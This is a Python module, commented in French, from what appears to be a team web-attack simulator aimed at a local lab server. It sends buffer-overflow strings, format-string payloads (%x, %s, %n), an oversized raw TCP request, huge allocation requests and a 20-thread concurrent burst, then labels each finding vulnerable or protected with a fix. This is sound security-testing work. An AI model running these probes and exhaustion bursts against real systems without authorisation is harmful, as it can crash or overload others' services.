"""Attaques bas niveau du Membre 5, en modules natifs uniquement
(socket, urllib, threading, time).

run(target, discovery) retourne exactement 2 resultats :
  1. Buffer Overflow & Format String
  2. Exceptional Conditions & Resource Exhaustion (OWASP A10)
"""

import re
import socket
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

AUTHOR = "Membre 5"
OVERFLOW_SIZES = [64, 128, 256, 512, 1024, 4096]
FORMAT_PAYLOADS = ["%x.%x.%x.%x.%x", "%s%s%s%s%s%s%s%s", "%n%n%n"]
BOUNDARY_INPUTS = ["", "abc", "0", "\x00", "-2147483648"]

REM_BOF = "Borner la taille des entrees et activer les protections compilateur (canaris, ASLR, DEP/NX)."
REM_EXC = "Gerer les exceptions et ne jamais exposer de trace technique ; borner et limiter les ressources."


def _get(url, timeout=5):
    req = urllib.request.Request(url, headers={"User-Agent": "AttackSim/M5"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.getcode(), r.read().decode("utf-8", "ignore")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "ignore") if e.fp else ""
    except (urllib.error.URLError, socket.timeout, OSError):
        return None, ""


def _url(base, path, param, value):
    return f"{base.rstrip('/')}{path}?{urllib.parse.urlencode({param: value})}"


def _result(name, owasp, target, status, severity, payload, proof, remediation):
    return {"author": AUTHOR, "attack_name": name, "owasp_category": owasp, "target": target,
            "status": status, "severity": severity, "payload": payload,
            "proof": proof, "remediation": remediation}


def _targets(discovery):
    targets = []
    if discovery:
        for e in discovery.get("url_params", []):
            for param in e.get("params", []):
                targets.append((e.get("path", "/"), param))
    if not targets:
        targets = [("/echo", "input"), ("/search", "q")]
    seen = set()
    return [t for t in targets if not (t in seen or seen.add(t))]


def _stack_leak(body):
    hexes = re.findall(r"\b[0-9a-f]{8}\b", (body or "").lower())
    return ".".join(hexes[:5]) if len(hexes) >= 3 else None


def attack_buffer_overflow(base, discovery, log, stop_event):
    name = "Buffer Overflow & Format String"
    owasp = "Software Attacks - Buffer Overflow / Format String (CWE-120/134)"
    target = base.rstrip("/") + "/echo?input="

    for path, param in _targets(discovery):
        if stop_event and stop_event.is_set():
            break
        tgt = f"{base.rstrip('/')}{path}?{param}="

        status, _ = _get(_url(base, path, param, "1"))
        if status and status >= 500:
            continue  # deja casse sur entree normale -> attaque 2

        offset, saw_ok = None, False
        for size in OVERFLOW_SIZES:
            status, _ = _get(_url(base, path, param, "A" * size))
            log(f"[BOF] {path}?{param}='A'*{size} -> {status}")
            if status is None or status >= 500:
                if saw_ok:
                    offset = size
                break
            saw_ok = True
        if offset:
            return _result(name, owasp, tgt, "VULNERABLE", "HIGH", f"{param}=AAAA... ({offset} octets)",
                           f"Crash HTTP 500 a {offset} octets alors que les tailles inferieures passaient.", REM_BOF)

        for payload in FORMAT_PAYLOADS:
            status, body = _get(_url(base, path, param, payload))
            leak = _stack_leak(body)
            log(f"[FMT] {path}?{param}={payload} -> {status} leak={bool(leak)}")
            if leak:
                return _result(name, owasp, tgt, "VULNERABLE", "HIGH", f"{param}={payload}",
                               f"Fuite d'adresses de la pile : {leak}", REM_BOF)
            if status and status >= 500:
                ctrl, _ = _get(_url(base, path, param, "Z" * len(payload)))
                if ctrl is None or ctrl < 500:
                    return _result(name, owasp, tgt, "VULNERABLE", "MEDIUM", f"{param}={payload}",
                                   f"Crash HTTP {status} sur le format mais pas sur une chaine temoin.", REM_BOF)

    if not (stop_event and stop_event.is_set()):
        p = urllib.parse.urlparse(base if "://" in base else "http://" + base)
        if _socket_crash(p.hostname or "127.0.0.1", p.port or 80, log):
            return _result(name, owasp, f"{p.hostname}:{p.port}", "VULNERABLE", "MEDIUM",
                           "requete surdimensionnee via socket TCP",
                           "Connexion coupee sans reponse sur une requete surdimensionnee.", REM_BOF)

    return _result(name, owasp, target, "PROTECTED", "LOW", "A*N et %x/%s/%n",
                   "Aucun crash ni fuite memoire : les entrees semblent bornees et encodees.", REM_BOF)


def _socket_crash(host, port, log, size=8192):
    payload = ("GET /" + "A" * size + " HTTP/1.1\r\nHost: " + host + "\r\n\r\n").encode()
    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            sock.sendall(payload)
            sock.settimeout(5)
            try:
                data = sock.recv(256)
            except socket.timeout:
                data = b""
        log(f"[TCP] {host}:{port} 'A'*{size} -> {len(data)} octets")
        return not data
    except OSError:
        return False


def attack_exceptional_conditions(base, discovery, log, stop_event):
    name = "Exceptional Conditions & Resource Exhaustion"
    owasp = "A10:2025 - Exceptional Conditions / Resource Exhaustion (CWE-209/400)"

    t0 = time.perf_counter()
    status, _ = _get(_url(base, "/api/alloc", "n", "5000000"), timeout=10)
    elapsed = time.perf_counter() - t0
    log(f"[DOS] /api/alloc?n=5000000 -> {status} en {elapsed:.2f}s")
    if status == 200:
        return _result(name, owasp, base.rstrip("/") + "/api/alloc?n=", "VULNERABLE", "HIGH", "n=5000000",
                       f"Allocation massive acceptee sans borne (200 en {elapsed:.2f}s).", REM_EXC)

    for value in BOUNDARY_INPUTS:
        if stop_event and stop_event.is_set():
            break
        status, body = _get(_url(base, "/api/compute", "value", value))
        if "Traceback" in body and status and status >= 500:
            log(f"[EXC] /api/compute?value={value!r} -> trace exposee")
            return _result(name, owasp, base.rstrip("/") + "/api/compute?value=", "VULNERABLE", "MEDIUM",
                           f"value={value!r}", "La reponse d'erreur expose une trace technique (Traceback).", REM_EXC)

    if not (stop_event and stop_event.is_set()) and _burst_fails(base, log, stop_event):
        return _result(name, owasp, base.rstrip("/") + "/api/alloc?n=", "VULNERABLE", "MEDIUM",
                       "20 requetes concurrentes", "Echecs sous charge concurrente (epuisement de ressources).", REM_EXC)

    return _result(name, owasp, base.rstrip("/") + "/api/compute?value=", "PROTECTED", "LOW",
                   "entrees limites + allocation massive",
                   "Entrees bornees et erreurs gerees sans fuite de trace.", REM_EXC)


def _burst_fails(base, log, stop_event, workers=20):
    results, lock = [], threading.Lock()

    def worker():
        if stop_event and stop_event.is_set():
            return
        status, _ = _get(_url(base, "/api/alloc", "n", "1000000"), timeout=8)
        with lock:
            results.append(status)

    threads = [threading.Thread(target=worker) for _ in range(workers)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    failures = sum(1 for s in results if s is None or (s or 0) >= 500)
    log(f"[DOS] rafale {workers} requetes -> {failures} echec(s)")
    return failures > 0


def run(target="http://127.0.0.1:5000", discovery=None, crawl=None, crawl_map=None,
        stop_event=None, log_callback=None, progress_callback=None, **kwargs):
    log = log_callback or (lambda m: None)
    progress = progress_callback or (lambda v: None)
    disc = discovery or crawl or crawl_map

    log("[M5] Attaques bas niveau en cours.")
    progress(10)
    f1 = attack_buffer_overflow(target, disc, log, stop_event)
    progress(60)
    f2 = attack_exceptional_conditions(target, disc, log, stop_event)
    progress(100)
    log(f"[M5] Termine : attaque 1 = {f1['status']}, attaque 2 = {f2['status']}.")
    return [f1, f2]
